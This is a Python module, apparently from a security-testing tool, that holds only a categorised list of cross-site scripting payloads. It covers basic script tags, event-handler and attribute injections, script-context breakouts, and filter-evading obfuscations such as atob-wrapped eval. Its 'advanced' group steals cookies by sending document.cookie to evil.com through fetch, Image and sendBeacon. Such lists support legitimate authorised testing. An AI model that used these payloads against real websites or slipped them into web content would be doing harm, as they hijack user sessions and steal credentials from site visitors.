"""攻击载荷库 — XSS"""
XSS_PAYLOADS = {
    "basic": [
        "<script>alert(1)</script>",
        "<script>alert(document.cookie)</script>",
        "<img src=x onerror=alert(1)>",
        "<body onload=alert(1)>",
        "<svg onload=alert(1)>",
    ],
    "event_handlers": [
        "<img src=x onerror=alert(1)>",
        "<body onload=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<select onfocus=alert(1) autofocus>",
        "<textarea onfocus=alert(1) autofocus>",
        "<video><source onerror=alert(1)>",
        "<marquee onstart=alert(1)>",
    ],
    "attribute_injection": [
        "\" onfocus=alert(1) autofocus=\"",
        "' onfocus='alert(1)' autofocus='",
        "\"><script>alert(1)</script>",
    ],
    "script_context": [
        "';alert(1);//",
        "\";alert(1);//",
        "</script><script>alert(1)</script>",
    ],
    "obfuscated": [
        "<img src=x onerror=&#97;lert(1)>",
        "<script>eval(atob('YWxlcnQoMSk='))</script>",
        "<img src=x onerror=\"\\x61lert(1)\">",
        "<scr<script>ipt>alert(1)</scr</script>ipt>",
    ],
    "advanced": [
        "<script>fetch('http://evil.com/?c='+document.cookie)</script>",
        "<script>new Image().src='http://evil.com/?c='+document.cookie</script>",
        "<script>navigator.sendBeacon('http://evil.com',document.cookie)</script>",
    ],
}
